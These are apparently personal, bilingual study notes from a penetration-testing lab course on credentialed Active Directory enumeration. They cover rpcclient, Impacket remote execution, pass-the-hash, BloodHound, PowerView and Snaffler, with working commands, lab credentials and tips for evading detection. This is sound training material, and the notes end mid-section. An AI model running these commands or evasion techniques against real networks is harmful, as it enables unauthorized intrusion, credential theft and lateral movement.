While looking at users in rpcclient, you may notice a field called `rid:` beside each user. A [Relative Identifier (RID)](https://docs.microsoft.com/en-us/windows/security/identity-protection/access-control/security-identifiers) is a unique identifier (represented in hexadecimal format) utilized by Windows to track and identify objects. To explain how this fits in, let's look at the examples below:
- The [SID](https://docs.microsoft.com/en-us/windows/security/identity-protection/access-control/security-identifiers) for the INLANEFREIGHT.LOCAL domain is: `S-1-5-21-3842939050-3880317879-2865463114`.
- When an object is created within a domain, the number above (SID) will be combined with a RID to make a unique value used to represent the object.
- So the domain user `htb-student` with a RID:0x457 Hex 0x457 would = decimal `1111`, will have a full user SID of: `S-1-5-21-3842939050-3880317879-2865463114-1111`.
- This is unique to the `htb-student` object in the INLANEFREIGHT.LOCAL domain and you will never see this paired value tied to another object in this domain or any other.

>[!Important]
>**Lo más importante de esta sección:** hay RIDs que son **siempre iguales en cualquier Windows**. El caso clave es el Administrador integrado del dominio: siempre tiene `RID 0x1f4`, que en decimal es **500**. Esto es oro para un atacante, porque no importa cómo hayan renombrado la cuenta de administrador, si encuentras el RID 500 **sabes que es el admin real** del dominio. Lo mismo aplica a `guest` (501) y `krbtgt` (502).

### Por qué esto importa en tu flujo

`rpcclient` te da una vía de enumeración **que no depende de los shares**. Con solo acceso autenticado (o incluso sesión nula en dominios mal configurados) a través de IPC$/RPC puedes:

1. Sacar la lista completa de usuarios (`enumdomusers`) → material para spraying o Kerberoasting.
2. Identificar cuentas valiosas por su RID (el 500 real, cuentas `_adm`).
3. Revisar el estado de cada cuenta (`queryuser`) antes de atacarla, para no bloquearla.
#### RPCClient User Enumeration By RID

```shell
rpcclient $> queryuser 0x457
```
#### Enumdomusers

```shell
rpcclient $> enumdomusers

user:[administrator] rid:[0x1f4]
user:[guest]         rid:[0x1f5]
user:[krbtgt]        rid:[0x1f6]
user:[lab_adm]       rid:[0x3e9]
user:[htb-student]   rid:[0x457]
user:[avazquez]      rid:[0x458]
user:[pfalcon]       rid:[0x459]
user:[fanthony]      rid:[0x45a]
user:[wdillard]      rid:[0x45b]
user:[lbradford]     rid:[0x45c]
user:[sgage]         rid:[0x45d]
user:[asanchez]      rid:[0x45e]
user:[dbranch]       rid:[0x45f]
user:[ccruz]         rid:[0x460]
user:[njohnson]      rid:[0x461]
user:[mholliday]     rid:[0x462]
```
## Impacket Toolkit

Impacket is a versatile toolkit that provides us with many different ways to enumerate, interact, and exploit Windows protocols and find the information we need using Python. The tool is actively maintained and has many contributors, especially when new attack techniques arise. We could perform many other actions with Impacket, but we will only highlight a few in this section; [wmiexec.py](https://github.com/SecureAuthCorp/impacket/blob/master/examples/wmiexec.py) and [psexec.py](https://github.com/SecureAuthCorp/impacket/blob/master/examples/psexec.py). Earlier in the poisoning section, we grabbed a hash for the user `wley` with `Responder` and cracked it to obtain the password `transporter@4`. We will see in the next section that this user is a local admin on the `ACADEMY-EA-FILE` host. We will utilize the credentials for the next few actions.
#### Using psexec.py

To connect to a host with psexec.py, we need credentials for a user with local administrator privileges.

```shell
psexec.py inlanefreight.local/wley:'transporter@4'@172.16.5.125
```

>[!Important]
>The credentials must have admin privilegies
#### Using wmiexec.py

En lugar de crear un servicio como psexec, `wmiexec.py` abusa de WMI para lanzar los comandos. Por debajo, igual que lo demás, viaja sobre RPC a través de IPC$.
### Las diferencias clave frente a psexec.py

1. **Shell semi-interactiva.** Esto es importante y a veces confunde: no es una shell "real" persistente. Cada comando que escribes abre una ejecución nueva, corre el comando y recoge la salida. En la práctica se siente como una shell, pero por dentro son ejecuciones independientes. Consecuencia práctica: cosas que dependen de mantener estado entre comandos (como `cd` de forma persistente, o lanzar un proceso interactivo) se comportan raro.
2. **No deja archivos ni ejecutables en el host.** A diferencia de psexec, que subía un binario aleatorio al `ADMIN$`, wmiexec **no escribe nada en disco** en el objetivo. Esto elimina uno de los artefactos forenses más fáciles de detectar.
3. **Genera menos logs.** Al no crear un servicio, no dispara el evento 7045 (creación de servicio) que delataba a psexec. Deja un rastro más tenue.
4. **Corre como el usuario admin local con el que te conectaste, NO como SYSTEM.** Este es el punto más sutil y el de mayor valor para evadir detección. psexec te daba SYSTEM, lo cual es potente pero también llamativo: ver a la cuenta SYSTEM ejecutando `whoami`, `net user`, etc., es una señal de alarma clásica para un analista. Con wmiexec, los comandos aparecen ejecutados por una cuenta de usuario normal (ej. `forend`), que **se parece mucho más a actividad administrativa legítima**. Para alguien cazando una intrusión, eso pasa más desapercibido.

```shell
wmiexec.py inlanefreight.local/wley:'transporter@4'@172.16.5.5
```
## Windapsearch

[Windapsearch](https://github.com/ropnop/windapsearch) is another handy Python script we can use to enumerate users, groups, and computers from a Windows domain by utilizing LDAP queries. It is present in our attack host's /opt/windapsearch/ directory.### La diferencia frente a lo que ya usaste

Hasta ahora enumeraste por dos vías: RPC (con `rpcclient` y `enumdomusers`) y SMB (shares con CME/smbmap). `windapsearch` usa una **tercera vía: LDAP**, que es el protocolo propio de directorios sobre el que se construye Active Directory. Es el mismo protocolo que `DomainPasswordSpray` usaba por debajo para armar su lista de 2940 usuarios, pero aquí lo consultas tú directamente y de forma más dirigida.

¿Por qué tener varias vías? Porque los permisos y las defensas varían. A veces RPC está restringido pero LDAP responde, o al revés. LDAP además te deja hacer consultas **más ricas y filtradas** que `enumdomusers`, que solo escupe la lista plana.
### Sintaxis y módulos útiles

```shell
python3 windapsearch.py --dc-ip 172.16.5.5 -u forend@inlanefreight.local -p Klmcargo2 -U
```

- `--dc-ip 172.16.5.5` → IP del Domain Controller al que se consulta por LDAP.
- `-u forend@inlanefreight.local -p Klmcargo2` → credenciales. LDAP autenticado te da mucha más visibilidad que una consulta anónima.
- `-U` → módulo que lista **todos los usuarios** (equivalente LDAP a `enumdomusers`).
#### Windapsearch - Domain Admins

```shell
python3 windapsearch.py --dc-ip 172.16.5.5 -u forend@inlanefreight.local -p Klmcargo2 --da
```
#### Windapsearch - Privileged Users

```shell
python3 windapsearch.py --dc-ip 172.16.5.5 -u forend@inlanefreight.local -p Klmcargo2 -PU
```
## Bloodhound

Es una de las herramientas de mayor impacto jamás publicadas para auditar la seguridad de Active Directory. La idea central: en un dominio real hay **cantidades enormes de datos** (usuarios, grupos, permisos, sesiones) que a mano tardarías días en cruzar. BloodHound toma todo eso y lo convierte en un **grafo visual de "rutas de ataque"** (attack paths).

La clave es que usa **teoría de grafos**. En vez de ver listas sueltas, ves **relaciones**: "este usuario es admin local de este equipo", "en ese equipo hay una sesión de un Domain Admin", "por lo tanto, si comprometo al primer usuario, puedo saltar hasta Domain Admin".
### Las dos partes del sistema

El texto aclara que BloodHound son **dos componentes separados**:

1. **El colector (ingestor):** el que va al dominio y recolecta los datos. Hay dos versiones:
    
    - **SharpHound**, escrito en C#, para correr **desde un Windows** ya comprometido.
    - **BloodHound.py**, para correr **desde tu host de ataque Linux** con credenciales de dominio. Esta es la que usarás en esta sección, porque estás operando desde Kali/Linux, no desde una máquina Windows interna.
    
    El colector produce **archivos JSON** con todo lo recopilado.
    
2. **La GUI de BloodHound:** la aplicación gráfica donde **subes esos JSON** y exploras el grafo. Ahí corres consultas.

El flujo es: `BloodHound.py (recolecta) → archivos JSON → GUI (los cargas y visualizas)`.
#### BloodHound.py Options

Running `bloodhound-python -h` from our Linux attack host will show us the options available.

```shell
bloodhound-python -h

usage: bloodhound-python [-h] [-c COLLECTIONMETHOD] [-u USERNAME]
                         [-p PASSWORD] [-k] [--hashes HASHES] [-ns NAMESERVER]
                         [--dns-tcp] [--dns-timeout DNS_TIMEOUT] [-d DOMAIN]
                         [-dc HOST] [-gc HOST] [-w WORKERS] [-v]
                         [--disable-pooling] [--disable-autogc] [--zip]

Python based ingestor for BloodHound
For help or reporting issues, visit https://github.com/Fox-IT/BloodHound.py

optional arguments:
  -h, --help            show this help message and exit
  -c COLLECTIONMETHOD, --collectionmethod COLLECTIONMETHOD
                        Which information to collect. Supported: Group,
                        LocalAdmin, Session, Trusts, Default (all previous),
                        DCOnly (no computer connections), DCOM, RDP, PSRemote,
                        LoggedOn, ObjectProps, ACL, All (all except LoggedOn).
                        You can specify more than one by separating them with
                        a comma. (default: Default)
  -u USERNAME, --username USERNAME
                        Username. Format: username[@domain]; If the domain is
                        unspecified, the current domain is used.
  -p PASSWORD, --password PASSWORD
                        Password
```
#### Executing BloodHound.py

```shell
sudo bloodhound-python -u 'forend' -p 'Klmcargo2' -ns 172.16.5.5 -d inlanefreight.local -c all
```
#### Viewing the Results

```shell
20220307163102_computers.json 20220307163102_domains.json 20220307163102_groups.json 20220307163102_users.json
```
### Paso 1: arrancar neo4j

```
sudo neo4j start
```

Esto conecta con lo que vimos antes: Cypher es el lenguaje de consultas **de neo4j**. Por eso BloodHound usa Cypher: hereda el lenguaje de la base de datos que tiene debajo.
### Paso 2: abrir la GUI

```
bloodhound
```

Once all of the above is done, we should have the BloodHound GUI tool loaded with a blank slate. Now we need to upload the data. We can either upload each JSON file one by one or zip them first with a command such as `zip -r ilfreight_bh.zip *.json` and upload the Zip file. We do this by clicking the `Upload Data` button on the right side of the window (green arrow). When the file browser window pops up to select a file, choose the zip file (or each JSON file) (red arrow) and hit `Open`.
### Paso 3: Comprimir en ZIP

```shell
zip -r ilfreight_bh.zip *.json
```
### Paso 4: Subir a la GUI

#### Uploading the Zip File

![BloodHound interface showing database info and file selection for 'BloodHound.zip' in Downloads folder.](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/143/bh-injest.png)

Now that the data is loaded, we can use the Analysis tab to run queries against the database. These queries can be custom and specific to what you decide using [custom Cypher queries](https://hausec.com/2019/09/09/bloodhound-cypher-cheatsheet/).
### El flujo completo hasta aquí

```
bloodhound-python (recolecta del dominio)  →  JSON/zip
sudo neo4j start                           →  levanta la base de grafos
bloodhound (GUI)                           →  te conectas a neo4j
arrastras el zip a la GUI                  →  se cargan los nodos y relaciones
corres consultas (pre-hechas o Cypher)     →  ves las attack paths
```

![BloodHound interface displaying pre-built analytics queries and a graph of Active Directory relationships.](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/143/bh-analysis.png)

The query chosen to produce the map above was `Find Shortest Paths To Domain Admins`.

1. **Database Info:** después de subir los datos, esta pestaña te da el **resumen numérico** de lo recolectado: cuántos usuarios, equipos, grupos, sesiones, etc. Sirve para verificar que la recolección salió completa. Si ves 0 sesiones, por ejemplo, sabes que algo falló o que el dominio restringió `NetSessionEnum` (lo que comentamos antes).
2. **Node Info (buscando un nodo como `Domain Users`):** cuando haces clic en un nodo, esta pestaña te muestra **todo lo que BloodHound sabe de ese objeto**. Para un grupo como `Domain Users` verías: cuántos miembros tiene, de qué es miembro, en qué equipos tiene acceso, qué permisos (ACLs) posee sobre otros objetos, etc. Es la vista de detalle de un solo objeto, lo opuesto al grafo global. Buscar `Domain Users` es un ejercicio clásico porque **casi toda cuenta pertenece a ese grupo**, así que si `Domain Users` tiene algún permiso peligroso, afecta a todos (un hallazgo muy común y grave).
3. **Analysis (consultas pre-construidas):** son los botones listos que mencionamos. El texto resalta que muchas son **muy potentes y encuentran vías de domain takeover rápido**. Ejemplos típicos: "Find Principals with DCSync Rights", "Shortest Paths to Unconstrained Delegation Systems", "Find Kerberoastable Accounts". Son atajos a los ataques más conocidos de AD, sin que tengas que escribir la consulta.
4. **Raw Query + Cypher:** la caja al fondo de la pantalla donde pegas **consultas Cypher personalizadas**. Aquí es donde pasas de "usar lo pre-hecho" a "preguntar lo que tú quieras". El texto sugiere copiar consultas interesantes del cheatsheet de Cypher, pegarlas y presionar enter. Esto conecta directo con tu idea de crear tus propias herramientas: Cypher es tu lenguaje para definir lógica de búsqueda a medida sobre el grafo.
## Exercise
### What AD User has a RID equal to Decimal 1170?

```sgell
user:[mhicks] rid:[0x491]
user:[mmorgan] rid:[0x492] <-- Decimal 1170
user:[dclick] rid:[0x493]
```
### What is the membercount: of the "Interns" group?

```shell
rpcclient $> enumdomgroups

group:[Interns] rid:[0xff0]

## THROUGHT HELP COMMAND I FOUND
queryusergroups		Query user groups
queryuseraliases		Query user aliases
querygroupmem		Query group membership

```
# Credentialed Enumeration - from Windows
## TTPs

The first tool we will explore is the [ActiveDirectory PowerShell module](https://docs.microsoft.com/en-us/powershell/module/activedirectory/?view=windowsserver2022-ps). When landing on a Windows host in the domain, especially one an admin uses, there is a chance you will find valuable tools and scripts on the host.
#### 1. Get-ADDomain — info del dominio

Ya corriste esto. Lo más valioso de la salida:

- **DomainSID: `S-1-5-21-3842939050-3880317879-2865463114`** → el mismo prefijo que combinabas con los RIDs.
- **ChildDomains: `LOGISTICS.INLANEFREIGHT.LOCAL`** → ¡hay un **dominio hijo**! Esto es importantísimo, porque las relaciones padre-hijo son una vía clásica de escalada entre dominios.
- **DomainMode: `Windows2016Domain`** → el nivel funcional, que te dice qué ataques y características están disponibles.
- **PDCEmulator / RIDMaster / InfrastructureMaster: `ACADEMY-EA-DC01`** → los roles FSMO, que te identifican **cuál es el DC principal**.

#### 2. Get-ADUser filtrando por SPN — caza de Kerberoasting

```powershell
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName
```

- `-Filter {ServicePrincipalName -ne "$null"}` → trae **solo las cuentas que tienen un SPN (Service Principal Name) asignado**.
- `-Properties ServicePrincipalName` → le dice que incluya esa propiedad en la salida (por defecto Get-ADUser no la muestra).

**Por qué importa:** las cuentas con SPN son **cuentas de servicio**, y son vulnerables a **Kerberoasting**, un ataque donde pides un ticket Kerberos de esa cuenta y lo crackeas offline para sacar su contraseña. El texto dice que lo cubrirá a fondo después. Los resultados (`adfs`, `backupagent`) son justamente cuentas de servicio: objetivos de primera.

Fíjate en `backupagent` aquí, porque vuelve a aparecer más abajo.

#### 3. Get-ADTrust -Filter * — relaciones de confianza

```powershell
Get-ADTrust -Filter *
```

Lista las **relaciones de confianza (trusts)** del dominio. De la salida, lo que debes leer en cada trust:

- **Direction: `BiDirectional`** → la confianza va en ambos sentidos (los dos dominios confían entre sí).
- **IntraForest: `True`** (para LOGISTICS) → es un trust **dentro del mismo bosque** (el dominio hijo).
- **ForestTransitive: `True`** (para FREIGHTLOGISTICS.LOCAL) → es un trust con **otro bosque** distinto.

**Por qué importa:** los trusts son autopistas entre dominios. El texto lo dice: esto sirve para después **abusar de la relación hijo→padre** (escalar de LOGISTICS a INLANEFREIGHT) y **atacar a través de trusts entre bosques** (saltar a FREIGHTLOGISTICS). Acabas de descubrir que hay tres dominios en juego, no uno.

Un dato técnico útil: `UsesRC4Encryption` y `UsesAESKeys` te dicen qué cifrado Kerberos usa el trust, lo que afecta a ciertos ataques.

#### 4. Get-ADGroup — enumerar grupos

powershell

```powershell
Get-ADGroup -Filter * | select name
```

- `-Filter *` → todos los grupos.
- `| select name` → el pipe pasa el resultado a `select`, que se queda **solo con la columna `name`**, para una lista limpia en vez del volcado completo de cada grupo.

En la lista salen los grupos de alto valor que siempre buscas: **Domain Admins, Enterprise Admins, Schema Admins, Backup Operators, Hyper-V Administrators**. Cada uno de esos es una vía a comprometer el dominio.

#### 5. Get-ADGroup -Identity — detalle de un grupo

powershell

```powershell
Get-ADGroup -Identity "Backup Operators"
```

Tomas un nombre interesante de la lista anterior y lo consultas a fondo. Lo clave de la salida:

- **SID: `S-1-5-32-551`** → ese `S-1-5-32-...` es un **grupo integrado (builtin)** con un RID well-known. 551 es siempre Backup Operators, en cualquier Windows.
- **GroupScope: `DomainLocal`** → el alcance del grupo.

Por qué Backup Operators importa tanto: sus miembros pueden **leer y escribir cualquier archivo** del sistema (para respaldos), lo que incluye los archivos de la base de datos de AD. De ahí que el texto diga que comprometer una cuenta de ese grupo puede llevarte a **tomar el dominio entero**.

#### 6. Get-ADGroupMember — miembros de un grupo

powershell

```powershell
Get-ADGroupMember -Identity "Backup Operators"
```

Te dice **quién pertenece** al grupo. Resultado: `backupagent`.
## PowerView

[PowerView](https://github.com/PowerShellMafia/PowerSploit/tree/master/Recon) is a tool written in PowerShell to help us gain situational awareness within an AD environment. Much like BloodHound, it provides a way to identify where users are logged in on a network, enumerate domain information such as users, computers, groups, ACLS, trusts, hunt for file shares and passwords, perform Kerberoasting, and more. It is a highly versatile tool that can provide us with great insight into the security posture of our client's domain.

|**Command**|**Description**|
|---|---|
|`Export-PowerViewCSV`|Append results to a CSV file|
|`ConvertTo-SID`|Convert a User or group name to its SID value|
|`Get-DomainSPNTicket`|Requests the Kerberos ticket for a specified Service Principal Name (SPN) account|
|**Domain/LDAP Functions:**||
|`Get-Domain`|Will return the AD object for the current (or specified) domain|
|`Get-DomainController`|Return a list of the Domain Controllers for the specified domain|
|`Get-DomainUser`|Will return all users or specific user objects in AD|
|`Get-DomainComputer`|Will return all computers or specific computer objects in AD|
|`Get-DomainGroup`|Will return all groups or specific group objects in AD|
|`Get-DomainOU`|Search for all or specific OU objects in AD|
|`Find-InterestingDomainAcl`|Finds object ACLs in the domain with modification rights set to non-built in objects|
|`Get-DomainGroupMember`|Will return the members of a specific domain group|
|`Get-DomainFileServer`|Returns a list of servers likely functioning as file servers|
|`Get-DomainDFSShare`|Returns a list of all distributed file systems for the current (or specified) domain|
|**GPO Functions:**||
|`Get-DomainGPO`|Will return all GPOs or specific GPO objects in AD|
|`Get-DomainPolicy`|Returns the default domain policy or the domain controller policy for the current domain|
|**Computer Enumeration Functions:**||
|`Get-NetLocalGroup`|Enumerates local groups on the local or a remote machine|
|`Get-NetLocalGroupMember`|Enumerates members of a specific local group|
|`Get-NetShare`|Returns open shares on the local (or a remote) machine|
|`Get-NetSession`|Will return session information for the local (or a remote) machine|
|`Test-AdminAccess`|Tests if the current user has administrative access to the local (or a remote) machine|
|**Threaded 'Meta'-Functions:**||
|`Find-DomainUserLocation`|Finds machines where specific users are logged in|
|`Find-DomainShare`|Finds reachable shares on domain machines|
|`Find-InterestingDomainShareFile`|Searches for files matching specific criteria on readable shares in the domain|
|`Find-LocalAdminAccess`|Find machines on the local domain where the current user has local administrator access|
|**Domain Trust Functions:**||
|`Get-DomainTrust`|Returns domain trusts for the current domain or a specified domain|
|`Get-ForestTrust`|Returns all forest trusts for the current forest or a specified forest|
|`Get-DomainForeignUser`|Enumerates users who are in groups outside of the user's domain|
|`Get-DomainForeignGroupMember`|Enumerates groups with users outside of the group's domain and returns each foreign member|
|`Get-DomainTrustMapping`|Will enumerate all trusts for the current domain and any others seen.|
First up is the [Get-DomainUser](https://powersploit.readthedocs.io/en/latest/Recon/Get-DomainUser/) function. This will provide us with information on all users or specific users we specify. Below we will use it to grab information about a specific user, `mmorgan`.
#### Domain User Information

```powershell
cd C:\Tools\ 
Import-Module .\PowerView.ps1 PS C:\htb> Get-DomainUser -Identity mmorgan -Domain inlanefreight.local | Select-Object -Property name,samaccountname,description,memberof,whencreated,pwdlastset,lastlogontimestamp,accountexpires,admincount,userprincipalname,serviceprincipalname,useraccountcontrol
```
#### Recursive Group Membership

```shell
Get-DomainGroupMember -Identity "Domain Admins" -Recurse
```
#### Trust Enumeration

```powershell
Get-DomainTrustMapping
```
#### Testing for Local Admin Access

```powershell
Test-AdminAccess -ComputerName ACADEMY-EA-MS01 

ComputerName IsAdmin 
------------ ------- 
ACADEMY-EA-MS01 True
```
#### Find-LocalAdminAccess — barrido de admin local en todo el dominio

```powershell
Find-LocalAdminAccess -Verbose
```

A diferencia de `Test-AdminAccess`, que prueba un host a la vez, esta función barre **todo el dominio** probando en qué equipos el usuario actual tiene privilegios de administrador local. Es la forma automatizada de encontrar "puntos de apoyo" para movimiento lateral sin tener que probar host por host a mano.

#### Find-DomainShare — shares alcanzables en todo el dominio

```powershell
Find-DomainShare -CheckShareAccess
```

Equivalente en PowerView al barrido de shares que hacíamos con `smbmap`/CME desde Linux, pero recorriendo todo el dominio de una vez. `-CheckShareAccess` filtra para mostrar solo los shares a los que el usuario actual realmente puede leer/escribir, en vez de listar todos los que existen (muchos de los cuales serán `NO ACCESS`).

#### Get-DomainUser -SPN — caza de cuentas Kerberoasteables (PowerView)

```powershell
Get-DomainUser -SPN | select samaccountname,serviceprincipalname
```

Es el equivalente en PowerView al `Get-ADUser -Filter {ServicePrincipalName -ne "$null"}` que vimos con el módulo nativo de AD: lista solo las cuentas con un SPN asignado, candidatas directas a **Kerberoasting**.

## SharpView

[SharpView](https://github.com/tevora-threat/SharpView) es el port a C#/.NET de PowerView. Se usa cuando el entorno tiene PowerShell endurecido — AMSI activo, logging de bloques de script, o **Constrained Language Mode** (visto más arriba en `Enumerating Security Controls`) — porque al ser un binario compilado corre **fuera del motor de PowerShell** y no dispara las mismas protecciones que bloquean o registran cmdlets de PowerShell.

```powershell
.\SharpView.exe Get-DomainUser -Identity mmorgan
```

La sintaxis de los comandos es casi idéntica a PowerView (mismos nombres de función), lo que lo hace fácil de usar si ya conocés PowerView — el cambio es la forma de invocarlo (binario `.exe` en vez de `Import-Module` + cmdlet).

## Snaffler

[Snaffler](https://github.com/SnaffCon/Snaffler) automatiza la "caza" de archivos sensibles (contraseñas, claves privadas, cadenas de conexión, config files) en todos los shares SMB alcanzables del dominio, algo que hasta ahora solo hacíamos de forma puntual con `spider_plus` de CME sobre un share a la vez.

```powershell
Snaffler.exe -s -d inlanefreight.local -o snaffler_log.txt -v data
```

- `-s`: muestra los resultados también por consola (además de guardarlos).
- `-d`: dominio objetivo.
- `-o`: archivo de salida.
- `-v data`: nivel de verbosidad (`data` muestra solo los hallazgos, sin ruido de debug).

**Qué buscar:** Snaffler clasifica cada archivo encontrado por color de severidad — `Black` y `Red` son los hallazgos de mayor interés (contraseñas en texto plano, claves privadas, archivos de configuración con credenciales embebidas) y conviene revisarlos primero antes que los `Yellow`/`Green` (ruido o hallazgos de bajo valor).

## Impacket — smbexec.py y comparación de los tres métodos de ejecución remota

Adicional a `psexec.py` y `wmiexec.py` ya vistos, Impacket incluye [smbexec.py](https://github.com/fortra/impacket/blob/master/examples/smbexec.py), presentado a veces como "psexec sigiloso" porque no sube un ejecutable al `ADMIN$`. La realidad es más matizada:

```shell
smbexec.py inlanefreight.local/wley:'transporter@4'@172.16.5.125
```

smbexec sigue creando un servicio Windows (como psexec), pero en vez de subir un binario, el servicio ejecuta directamente `cmd.exe` redirigiendo la salida a un archivo leído por SMB — y **repite este ciclo de crear/borrar un servicio en cada comando que escribís**. Esto es un matiz importante que se presta a confusión: no deja el artefacto de ejecutable aleatorio que sí deja psexec, pero en cambio genera **más eventos de creación de servicio (7045)** que psexec (que crea el servicio una sola vez), porque smbexec crea uno nuevo por cada comando.

### Tabla comparativa: psexec.py vs wmiexec.py vs smbexec.py

| | psexec.py | wmiexec.py | smbexec.py |
|---|---|---|---|
| Mecanismo | Crea un servicio que ejecuta un binario subido al `ADMIN$` | Usa WMI (`Win32_Process.Create`) vía DCOM/RPC, sin servicio | Crea un servicio que ejecuta `cmd.exe` directo, sin subir binario |
| Artefacto en disco | Sí — sube un ejecutable aleatorio al `ADMIN$` | No escribe ejecutables (solo un archivo de salida temporal) | No sube ejecutable, pero crea/borra un servicio por cada comando |
| Evento Windows clave | 7045 (creación de servicio), una vez | No genera 7045; deja 4688 por cada proceso | 7045 **repetido** en cada comando (más ruidoso en ese evento que psexec) |
| Contexto de ejecución | `NT AUTHORITY\SYSTEM` | El usuario que se autenticó (no SYSTEM) | `NT AUTHORITY\SYSTEM` |
| Tipo de shell | Semi-interactiva, se siente más "real" | Semi-interactiva: cada comando es una ejecución WMI independiente | Semi-interactiva, igual que wmiexec en la práctica |

### Pass-the-Hash con Impacket (`-hashes`)

Cualquiera de los tres acepta autenticarse con el hash NTLM en vez de la contraseña en texto plano, con el formato `LM:NT` (la parte LM puede dejarse vacía):

```shell
wmiexec.py -hashes :<NTLM_HASH> inlanefreight.local/wley@172.16.5.125
```

Esto es clave cuando ya tenés un hash (por ejemplo, volcado de un SAM local o capturado con Responder/Inveigh y crackeado) pero no la contraseña en claro — no hace falta crackear el hash si lo que buscás es autenticarte, no leer la contraseña.

## net rpc group members

Otra vía con herramientas nativas de Samba (como `rpcclient`) para resolver la membresía de un grupo específico, sin depender de PowerView ni de `Get-ADGroupMember`:

```shell
net rpc group members "Domain Admins" -U inlanefreight.local/forend%Klmcargo2 -S 172.16.5.5
```

- `group members "<nombre>"`: el grupo a consultar (entre comillas si tiene espacios).
- `-U dominio/usuario%contraseña`: credenciales.
- `-S <IP>`: el servidor (DC) al que consultar.

Es el equivalente de `rpcclient querygroupmem` pero resolviendo directamente los nombres de usuario en vez de devolver solo RIDs, lo que ahorra un paso de lookup manual.

### rpcclient — querygroupmem (resolver miembros por RID de grupo)

Complementando `enumdomusers`/`enumdomgroups` ya vistos, una vez que tenés el RID de un grupo de interés (ej. `Interns` con `rid:[0xff0]` del ejercicio anterior), podés resolver sus miembros directamente:

```shell
rpcclient $> querygroupmem 0xff0
```

Esto devuelve los RIDs de los usuarios miembros de ese grupo, que luego podés resolver individualmente con `queryuser <rid>` para obtener el nombre de cada uno.

## smbclient — acceso interactivo a un share

Para completar el trío `rpcclient`/`smbmap`/`smbclient` que ya aparecía en la tabla de puertos de `enum4linux`, el uso más básico de `smbclient` es conectarse de forma interactiva a un share específico (similar a un cliente FTP):

```shell
smbclient //172.16.5.5/Department_Shares -U inlanefreight.local/forend%Klmcargo2
```

Una vez dentro, se navega con comandos tipo FTP (`ls`, `cd`, `get <archivo>`, `mget *`). Es la herramienta más indicada cuando ya identificaste un share interesante (vía CME `--shares` o `smbmap`) y querés **navegarlo manualmente** en vez de solo listarlo o descargarlo todo de un tirón.

## NetExec (nxc) — notas adicionales sobre CrackMapExec/NetExec

CrackMapExec fue descontinuado y su sucesor activo es **NetExec** (`nxc`), con sintaxis casi idéntica (los ejemplos de arriba con `crackmapexec`/`cme` funcionan igual reemplazando el binario por `nxc`). Dos flags adicionales útiles que no se mostraron arriba:

```shell
nxc smb 172.16.5.0/23 -u forend -p Klmcargo2 -x whoami --continue-on-success
```

- `--continue-on-success`: por defecto, NetExec/CME deja de intentar autenticar en los demás hosts de un rango en cuanto una combinación de usuario/contraseña falla en alguno de ellos (para evitar lockouts durante un spray). `--continue-on-success` fuerza a que siga probando el resto del rango igual, útil cuando ya sabés que la credencial es válida y solo querés mapear en qué hosts funciona (ej. password reuse de administrador local).

```shell
smbmap -u forend -p Klmcargo2 -d INLANEFREIGHT.LOCAL -H 172.16.5.5 -R 'Department Shares' -A '.*\.(txt|xml|config)$' --download
```

- `--download`: a diferencia de solo listar (`-r`/`-R`), descarga directamente los archivos que matchean el patrón indicado con `-A`, sin tener que entrar a una sesión interactiva de `smbclient` para cada uno.

## Módulo ActiveDirectory — Get-ADComputer

Completando el repaso del módulo nativo (`Get-ADDomain`, `Get-ADUser`, `Get-ADGroup`, `Get-ADGroupMember`, `Get-ADTrust` ya vistos arriba), el último que falta es `Get-ADComputer`:

```powershell
Get-ADComputer -Filter * -Properties OperatingSystem | Select-Object Name,OperatingSystem
```

**Por qué importa:** `-Properties OperatingSystem` permite detectar rápidamente equipos con **sistemas operativos sin soporte** (Windows 7, Server 2008/2008 R2, etc.) que ya no reciben parches de seguridad — el mismo hallazgo que la consulta de BloodHound "Find Computers with Unsupported Operating Systems" expone de forma visual.

## BloodHound CE (Community Edition) — diferencias con el setup clásico

El flujo de `bloodhound-python` + `neo4j start` + app de escritorio `bloodhound` que documentamos más arriba corresponde a la versión **legacy** (BloodHound 4.x). **BloodHound CE** (la versión actual mantenida por SpecterOps) cambia la arquitectura de fondo:

- Corre como un **stack de contenedores Docker** (`docker compose up -d`) en vez de instalar neo4j y la app de escritorio por separado.
- **Neo4j** sigue siendo el motor de grafos por debajo, expuesto en los mismos puertos de siempre: **7474** (consola web HTTP de Neo4j) y **7687** (Bolt, el protocolo que usa la API para hablarle a la base).
- Se agrega **PostgreSQL** como base de datos de la propia aplicación (usuarios, configuración, auditoría) — algo que la versión legacy no tenía.
- La interfaz ya **no es una app de escritorio Electron**, sino una **interfaz web** (por defecto en `http://localhost:8080/ui`) servida por un contenedor de API separado del motor de grafos.
- La configuración de la API/credenciales iniciales se maneja vía el archivo de configuración generado en el setup (según la versión, `docker-compose.yml` + variables de entorno, o un `bhapi.json`/config equivalente) — revisar los logs del primer arranque, ahí se imprime la contraseña de admin inicial generada automáticamente.

El flujo de trabajo de ingesta (subir el zip/JSON generado por SharpHound o bloodhound-python) **no cambia** — solo cambia dónde y cómo corre la base de datos detrás de la interfaz.

## SharpHound.exe — recolección desde un host Windows

Mencionado antes como "el colector en C#, para correr desde un Windows ya comprometido" — la invocación típica:

```powershell
.\SharpHound.exe -c All --zipfilename ilfreight_sharphound
```

- `-c All`: recolecta **todos** los métodos de collection disponibles (sesiones, grupos, ACLs, trusts, admin local, GPOs, objetos). Es el equivalente de `-c all` en `bloodhound-python`.
- `--zipfilename`: nombre del zip de salida, listo para subir a la interfaz de BloodHound.

### Comparando métodos de collection: All vs LoggedOn vs DCOnly

| Método | Qué hace | Contacto con endpoints | Ruido / sigilo |
|---|---|---|---|
| `All` | Recolecta todo lo disponible (grupos, ACLs, trusts, sesiones, admin local, GPOs) | Toca cada host del dominio | El más completo, pero también el más ruidoso y lento |
| `LoggedOn` | Solo enumera sesiones activas por host (`NetSessionEnum`) | Toca cada host | Requiere privilegios de administrador local en cada host para ver todas las sesiones; sin eso, resultados incompletos |
| `DCOnly` | Consulta únicamente al Domain Controller (LDAP) | **No toca los endpoints**, solo el DC | El más sigiloso — cero contacto con estaciones de trabajo/servidores, pero no obtiene datos reales de sesiones ni de membresía de grupos locales por host (solo lo que es inferible vía LDAP/GPO) |

`DCOnly` es la opción preferida cuando el sigilo importa más que la completitud (por ejemplo, en una fase temprana del engagement antes de confirmar qué EDR hay desplegado en los endpoints).

### Consultas clave adicionales de BloodHound

Sumando a `Shortest Paths to Domain Admins` ya mencionada:

